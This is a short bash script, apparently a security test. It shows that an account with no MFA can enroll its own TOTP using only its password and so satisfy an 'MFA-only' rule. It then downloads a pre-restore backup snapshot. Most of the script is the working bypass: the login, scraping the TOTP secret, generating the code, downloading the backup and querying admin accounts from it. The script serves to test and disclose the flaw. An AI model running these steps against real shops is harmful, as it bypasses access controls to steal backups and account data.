#!/bin/bash
# R74 sec: the "pre-restore backups download only for an MFA account" rule (59e346f) is met by any restored MFA-less
# account that enrolls a TOTP for itself in Admin -> My account (password only). Run after r73_1_backup_mfa.sh part 2
# (the bundle with the MFA-less owner "evil" restored by the real owner).
. "$(dirname "$0")/lib.sh"
E=$W/out/evil2.jar
login $E evil Evil-owner-password-1
SNAP=$(rows $E | grep -i 'before' | head -1 | cut -d'|' -f1); echo "pre-restore snapshot: $SNAP"
T=$(csrf $E); curl -s -b $E -c $E -o /dev/null -w "download as evil (no MFA): %{http_code} %{content_type}\n" --data-urlencode "csrf_token=$T" --data-urlencode "path=$SNAP" --data-urlencode current_password=Evil-owner-password-1 "$B?p=backups&action=download"
flash $E
T=$(csrf $E my_account); curl -s -b $E -c $E -o /dev/null -w "evil: My account -> new TOTP (password only) %{http_code}\n" --data-urlencode "csrf_token=$T" --data-urlencode current_password=Evil-owner-password-1 "$B?p=my_account&action=mfa"
SECRET=$(curl -s -b $E -c $E "$B?p=my_account" | tr -d '\n' | grep -o 'data-my-account-enrollment>.*' | grep -o '<code>[A-Z2-7]\{16,\}</code>' | head -1 | sed 's/<[^>]*>//g'); echo "$SECRET" > $W/out/evil.totp
echo "evil's own secret: $SECRET (session still valid: $(curl -s -o /dev/null -w %{http_code} -b $E "$B?p=backups"))"
T=$(csrf $E); curl -s -b $E -c $E -o $W/out/snap.tar -w "download the pre-restore snapshot with evil's own code: %{http_code} %{content_type} %{size_download} bytes\n" --data-urlencode "csrf_token=$T" --data-urlencode "path=$SNAP" --data-urlencode current_password=Evil-owner-password-1 --data-urlencode "current_mfa=$(php $W/scripts/totp.php $W/shop $W/out/evil.totp)" "$B?p=backups&action=download"
tar xOf $W/out/snap.tar --wildcards '*.db' 2>/dev/null > $W/out/snap.sqlite && php $W/scripts/q.php $W/out/snap.sqlite "select username, mfa_required, length(totp_secret_encrypted) secret_len from admin_accounts"
